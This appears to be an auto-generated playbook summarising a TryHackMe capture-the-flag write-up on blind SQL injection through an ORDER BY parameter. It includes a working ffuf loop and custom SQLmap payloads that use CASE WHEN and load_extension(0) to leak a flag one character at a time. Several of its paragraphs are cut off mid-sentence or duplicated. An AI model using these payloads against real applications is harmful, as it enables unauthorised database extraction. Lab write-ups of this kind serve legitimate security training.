# Prioritise

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A91DD2DE400F06E4`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/prioritise.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/prioritise.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

I figured out three ways of doing this: two with the same technique but with different tools, and one with SQLmap

## Concept

I figured out three ways of doing this: two with the same technique but with different tools, and one with SQLmap

## Objective

Reproduce the documented solution for Prioritise and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution 2: use FFUF from the attack box
- Solution 3: SQLmap
- Solution 3: SQLmap (command 2)

## Tools

ffuf, burpsuite, sqlmap, file

## Phases

### exploitation: Solution 2: use FFUF from the attack box

If you dont have a corp willing to buy you $700NZD of burp suite professional, you can perform the same attack as solution 1 with ffuf. 1. you need a wordlist for the characters, like with burp. This can be created with the crunch tool: crunch 1 1 abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 > wordlist 2. while ffuf supports multiple wordlists, getting this to work for me was a bit tricky, so instead I used a simple bash op: What this does is, for each number in 1 to 40, call f

```bash
for i in {1..40}; do ffuf -u "http://{target_ip}/?order=(CASE%20WHEN%20(SELECT%20hex(substr(flag,$i,1))%20FROM%20flag)%20=%20hex('FUZZ')%20THEN%20id%20ELSE%20load_extension(0)%20END)" -w wordlist -ignore-body 2>/dev/null >> result; done
```

### exploitation: Solution 3: SQLmap

To get SQLmap working, there are two things that need to be done: you need a custom payload that will trigger an 'error based blind', and you need it to not treat 500 errors as operational failures. 1. To ignore 500s, there is the simple parameter I somehow missed entirely until I came back to the room the following day, --ignore-code=500 2. To create the custom payload, I took a look at /usr/share/sqlmap/xml/payloads/, where the various payloads SQLmap uses are. What I wanted was a boolean base

Documented artifact:

        Boolean-based blind - Parameter replace (CASE)
        1
        2
        1
        1,3
        3
        (CASE WHEN [INFERENCE] THEN [RANDNUM] ELSE NULL END)
        
            (CASE WHEN [RANDNUM]=[RANDNUM] THEN [RANDNUM] ELSE NULL END)
        
        
            (CASE WHEN [RANDNUM]=[RANDNUM1] THEN [RANDNUM] ELSE NULL END)

**Expected:** output of SQLmap (-v 5 will show you exactly what its running) 3.

### exploitation: Solution 3: SQLmap (command 2)

To get SQLmap working, there are two things that need to be done: you need a custom payload that will trigger an 'error based blind', and you need it to not treat 500 errors as operational failures. 1. To ignore 500s, there is the simple parameter I somehow missed entirely until I came back to the room the following day, --ignore-code=500 2. To create the custom payload, I took a look at /usr/share/sqlmap/xml/payloads/, where the various payloads SQLmap uses are. What I wanted was a boolean base

Documented artifact:

        CUSTOM Boolean-based blind - Parameter replace (CASE)
        1
        2
        1
        1,3
        3
        (CASE WHEN [INFERENCE] THEN [RANDNUM] ELSE load_extension(0) END)
        
            (CASE WHEN [RANDNUM]=[RANDNUM] THEN [RANDNUM] ELSE load_extension(0) END)
        
        
            (CASE WHEN [RANDNUM]=[RANDNUM1] THEN [RANDNUM] ELSE load_extension(0) END)

**Expected:** output of SQLmap (-v 5 will show you exactly what its running) 3.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/prioritise.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/prioritise.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
